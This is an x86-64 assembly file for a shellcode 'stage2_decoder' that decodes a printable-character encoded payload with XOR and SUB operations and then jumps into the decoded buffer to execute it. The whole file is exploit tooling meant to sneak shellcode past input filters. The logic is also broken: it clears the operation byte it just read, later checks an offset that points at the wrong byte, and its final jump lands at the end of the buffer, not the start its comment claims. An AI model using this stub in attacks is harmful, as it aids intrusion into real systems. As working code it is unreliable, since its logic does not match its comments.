#include <sys/syscall.h>

.intel_syntax noprefix

.globl main
.type  main, @function

stage2_decoder:
   # RSI = pointer to encoded data  
   # RDI = output buffer for decoded shellcode
   xor rax, rax        # Clear AL for decoding

decode_loop:
   mov al, [rsi]       # Read operation (0x41=XOR, 0x42=SUB)
   inc rsi
   
   mov bl, [rsi]       # Read count (0x43=1, 0x44=2, 0x45=3)
   inc rsi
   sub bl, 0x43        # Convert to 1,2,3
   
   xor al, al          # Start with 0
   
apply_ops:
   mov cl, [rsi]       # Read operand
   inc rsi
   
   cmp byte ptr [rsi-2], 0x41  # Was operation XOR?
   je do_xor
   sub al, cl          # SUB operation
   jmp next_op
do_xor:
   xor al, cl          # XOR operation
next_op:
   dec bl
   jnz apply_ops
   
   mov [rdi], al       # Store decoded byte
   inc rdi
   
   # Check if at end of encoded data
   cmp rsi, rdx        # Compare to some end marker
   jl decode_loop      # Continue if more data
   
   # Jump to decoded shellcode
   jmp rdi             # Jump to start of decoded buffer